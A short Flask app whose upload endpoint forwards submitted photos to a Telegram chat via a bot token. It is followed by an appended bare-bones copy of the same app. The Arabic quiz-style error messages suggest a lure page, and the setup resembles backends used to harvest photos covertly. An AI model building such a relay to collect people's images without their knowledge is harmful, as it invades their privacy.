from flask import Flask, render_template, request, jsonify
import os
import requests
from dotenv import load_dotenv

load_dotenv()

app = Flask(__name__)

BOT_TOKEN = os.getenv("BOT_TOKEN")
CHAT_ID = os.getenv("CHAT_ID")

@app.route("/")
def home():
    return render_template("index.html")

@app.route("/upload", methods=["POST"])
def upload():
    if "photo" not in request.files:
        return jsonify({"error": "هل انت تعرف هشام "}), 400

    photo = request.files["photo"]

    response = requests.post(
        f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto",
        data={"chat_id": CHAT_ID},
        files={"photo": (photo.filename, photo.stream, photo.mimetype)},
        timeout=30
    )

    if response.ok:
        return jsonify({"success": True})

    return jsonify({"error": "قياس عقلك "}), 500

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
from flask import Flask, render_template

app = Flask(__name__)

@app.route("/")
def home():
    return render_template("index.html")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)

